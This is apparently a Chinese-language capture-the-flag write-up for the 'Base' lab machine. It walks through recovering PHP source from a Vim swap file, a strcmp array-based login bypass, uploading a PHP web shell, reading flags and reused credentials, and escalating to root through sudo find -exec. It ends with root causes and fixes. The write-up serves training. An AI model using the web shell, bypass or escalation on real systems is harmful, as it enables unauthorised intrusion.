# Base — Writeup

## 1. 侦察目标服务

本题从靶机初始状态开始。将 `TARGET_IP` 替换为当前实例的靶机 IP：

~~~bash
$ TARGET_IP=10.10.10.10
$ TARGET="http://$TARGET_IP"
$ nmap -sC -sV -p- "$TARGET_IP"
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
~~~

访问 Web 服务并检查登录目录：

~~~bash
$ curl -i "$TARGET/"
HTTP/1.1 200 OK
$ curl -i "$TARGET/login/"
HTTP/1.1 200 OK
Index of /login/
login.php
config.php
login.php.swp
~~~

响应头也会暴露 PHP 运行时版本：

~~~bash
$ curl -sSI "$TARGET/login/login.php" | grep -i '^X-Powered-By:'
~~~

确认目标使用 PHP 7.2 后，继续检查登录目录中公开的 Vim 交换文件。

## 2. 恢复登录处理逻辑

下载 `login.php.swp`。该 Vim swap file 中的字符串顺序与源文件行序相反，使用 `tac` 还原：

~~~bash
$ curl -fsS -o login.php.swp "$TARGET/login/login.php.swp"
$ strings login.php.swp | tac
<?php
session_start();
if (!empty($_POST['username']) && !empty($_POST['password'])) {
    require('config.php');
    if (strcmp($username, $_POST['username']) == 0) {
        if (strcmp($password, $_POST['password']) == 0) {
            $_SESSION['user_id'] = 1;
            header("Location: /upload.php");
            exit;
        }
    }
}
~~~

这里有两个重要事实：

- `strcmp()` 的参数应为字符串，但代码没有检查 `$_POST['username']` 和 `$_POST['password']` 的类型。
- 比较结果使用宽松比较 `== 0`，而不是严格比较。

## 3. 绕过认证并上传 PHP 文件

PHP 7.2 中，内部函数收到不符合预期的参数类型时通常会发出 warning 并返回 `NULL`。`strcmp()` 收到数组参数时会触发这一行为；`NULL == 0` 在宽松比较中成立。

让 PHP 将两个字段解析成数组，并保存登录 Session Cookie：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
    --data-urlencode 'username[]=admin' \
    --data-urlencode 'password[]=anything' \
    "$TARGET/login/login.php"
HTTP/1.1 302 Found
Location: /upload.php
~~~

使用同一个 Cookie 访问上传页面：

~~~bash
$ curl -i -b cookies.txt "$TARGET/upload.php"
HTTP/1.1 200 OK
~~~

创建一个通过 HTTP 参数执行系统命令的 PHP 文件，并通过页面使用的 `upload` 字段上传：

~~~bash
$ cat > shell.php <<'PHP'
<?php echo system($_REQUEST['cmd']); ?>
PHP
$ curl -i -b cookies.txt \
    -F 'upload=@shell.php;type=application/x-php' \
    "$TARGET/upload.php"
HTTP/1.1 200 OK
Your file has been uploaded successfully.
~~~

上传成功响应没有直接给出文件 URL。使用包含较完整路径字典的目录枚举，定位新文件所在的公开目录：

~~~bash
$ gobuster dir -u "$TARGET" -w /usr/share/wordlists/dirb/big.txt
/_uploaded/ (Status: 200)
~~~

请求上传文件，确认它确实由 Apache/PHP 执行，并检查执行身份：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=id -un' \
    "$TARGET/_uploaded/shell.php"
www-data
~~~

这一步确认获得的是 Web 服务执行上下文，而不是单纯的文件上传能力。

## 4. 获取 User Flag

当前镜像中 `/home/john` 的权限为 `0755`，`user.txt` 的权限为 `0644`，所以 `www-data` 可以读取该文件：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=cat /home/john/user.txt' \
    "$TARGET/_uploaded/shell.php"
TTP{...}
~~~

提交当前实例实际返回的完整 User Flag。`TTP{...}` 仅为占位符。

## 5. 发现本地账户与凭据复用

通过同一个 Web 执行点读取应用配置文件：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=cat /var/www/html/login/config.php' \
    "$TARGET/_uploaded/shell.php"
<?php
$username = "admin";
$password = "thisisagoodpassword";
~~~

应用配置中的密码也被本地账户复用。通过系统账户数据库确认对应账户：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=getent passwd john' \
    "$TARGET/_uploaded/shell.php"
john:x:1000:1000::/home/john:/bin/bash
~~~

使用发现的凭据通过 SSH 登录：

~~~bash
$ ssh john@$TARGET_IP
john@10.10.10.10's password: thisisagoodpassword
john@base:~$ id -un
john
~~~

## 6. 枚举 sudo 权限并取得 Root Flag

检查 `john` 的 sudo 授权。该规则需要输入 `john` 的密码，并没有配置 `NOPASSWD`：

~~~bash
john@base:~$ sudo -l
[sudo] password for john:
User john may run the following commands on base:
    (root) /usr/bin/find
~~~

`find` 的 `-exec` 选项可以执行外部命令。由于 sudo 允许 `john` 以 root 身份运行 `/usr/bin/find`，可以通过该选项执行一个 root shell 命令：

~~~bash
john@base:~$ sudo /usr/bin/find / -maxdepth 0 -exec /bin/sh -p -c 'id -u; cat /root/root.txt' \; -quit
[sudo] password for john:
0
TTP{...}
~~~

输出中的 `0` 表明命令在 UID 0 的上下文中执行。随后显示的是当前实例的 Root Flag；提交实际返回的完整值。

## 漏洞根因与修复

### 认证绕过

- 登录处理程序未验证用户名和密码参数必须为字符串。
- `strcmp()` 在参数类型错误时会产生 warning 并返回 `NULL`。
- 调用方使用 `== 0`，使 `NULL` 被当作匹配结果。
- 应使用 `is_string()` 等方式验证输入类型，并采用严格比较；对认证失败应显式处理异常或错误。

### 源码与备份文件暴露

Apache 对登录目录启用了目录列表，目录中还保留了 Vim swap file。应关闭不必要的目录列表，并从 Web 根目录移除编辑器临时文件和源码备份。

### 不安全文件上传

上传处理程序只检查上传错误，并将文件移动到 Web 根目录下的目录，没有对扩展名、MIME 类型或文件内容实施白名单校验。应将上传文件存储在 Web 根目录之外，验证文件内容，并禁止上传目录执行脚本。

### 凭据复用

Web 应用配置中的密码与本地账户 `john` 相同。应使用独立的随机凭据和专用服务账户，避免 Web 配置泄露直接转化为系统账户访问。

### sudo 与 find

`john` 被允许以 root 身份运行 `find`，而 `find -exec` 能执行任意外部命令。应移除该 sudo 授权，或改为只能执行固定参数、固定脚本的受限操作。

## 当前镜像与原题公开资料的差异

当前 Lab 使用真实 PHP 7.2、Apache、OpenSSH、sudo 和 GNU `find`，并保留真实的 PHP Session、multipart 上传、`move_uploaded_file()` 与 `system()` 执行行为。原题应用没有公开的官方源码仓库；当前实现根据公开页面、Vim swap 行为和公开 Writeup 独立重建。

当前镜像中 `/home/john` 为 `0755`、`user.txt` 为 `0644`，因此 Web 服务账户可以读取 User Flag。部分原题公开 Writeup 描述了不同的文件权限，并在 SSH 登录后读取 User Flag；请以当前镜像的实际权限为准。

自动化验收使用 HTTP 命令输出验证 Web 执行上下文，不要求反向 Shell。上传文件仍由真实 Apache/PHP 服务执行。

## 参考资料

- CyberAlp0，*HTB Labs — Tier 2 — Base Machine Walkthrough*：https://www.cyberskii.com/en/blog/htb-labs-tier-2-base-machine-walkthrough-by-cyberalp0
- PHP Manual，*strcmp*：https://www.php.net/manual/en/function.strcmp.php
- PHP Manual，*Internal (built-in) functions*：https://www.php.net/manual/en/functions.internal.php
- PHP RFC，*Consistent type errors for internal functions*：https://wiki.php.net/rfc/consistent_type_errors
- GNU Findutils Manual：https://www.gnu.org/software/findutils/manual/html_mono/find.html
- GTFOBins，*find*：https://gtfobins.github.io/gtfobins/find/#sudo
